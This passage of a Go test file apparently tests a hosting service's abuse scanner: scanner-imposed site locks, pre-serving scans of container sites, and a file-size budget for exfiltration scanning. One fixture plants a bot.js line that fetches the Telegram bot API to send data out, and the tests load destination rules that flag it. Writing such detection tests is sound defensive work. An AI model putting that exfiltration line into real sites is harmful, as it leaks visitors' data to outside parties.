	s.ApplyScan(site, results) // "already locked": recorded
	released, err := s.ReleaseLock(site, LockByAccount)
	if err != nil || released {
		t.Fatalf("ReleaseLock = %v, %v", released, err)
	}
	got := reload(t, s, site)
	if got.Meta.Locked == nil || got.Meta.Locked.By != LockByScanner || !strings.Contains(got.Meta.Locked.Reason, "suspended") {
		t.Fatalf("lock %+v", got.Meta.Locked)
	}
	// a trusted site is released as before
	s2, _ := guardedStore(t)
	site2, _, _ := s2.Create()
	s2.SetTrusted(site2, true)
	s2.SaveFile(site2, "index.html", strings.NewReader(kit))
	s2.SetLock(site2, &SiteLock{By: LockByAccount})
	if released, _ := s2.ReleaseLock(site2, LockByAccount); !released {
		t.Error("a trusted site stays locked after the unsuspension")
	}
}

func TestScanBeforeServingIgnoresTheContainerExemption(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.Update(site, func(m *Meta) error { m.Mode = ModeContainer; return nil })
	site = reload(t, s, site)
	if err := s.SaveFile(site, "app/index.html", strings.NewReader(kit)); err != nil {
		t.Fatalf("a container site only flags: %v", err)
	}
	if err := s.ScanBeforeServing(site); !errors.Is(err, ErrHeld) {
		t.Fatalf("ScanBeforeServing = %v", err)
	}
	if got := reload(t, s, site); got.Meta.Locked == nil {
		t.Fatal("not held")
	}
}

func TestExfilBudgetSkipsAnOversizedFile(t *testing.T) {
	s, _ := guardedStore(t)
	site, _, _ := s.Create()
	s.SetScanner(nil)
	s.SaveFile(site, "big.txt", bytes.NewReader(bytes.Repeat([]byte("a"), 2048)))
	s.SaveFile(site, "bot.js", strings.NewReader(`fetch("https://api.telegram.org/bot"+t)`))
	s.SetScanner(abuse.NewLoader(""))
	d, _ := abuse.Defaults().Destination("https://api.telegram.org/bot1")
	results, _, err := s.scanContent(site, abuse.DestinationRules(d), 10, 1024)
	if err != nil || len(results) != 1 || results[0].Path != "bot.js" {
		t.Fatalf("results %+v %v", results, err)
	}
}
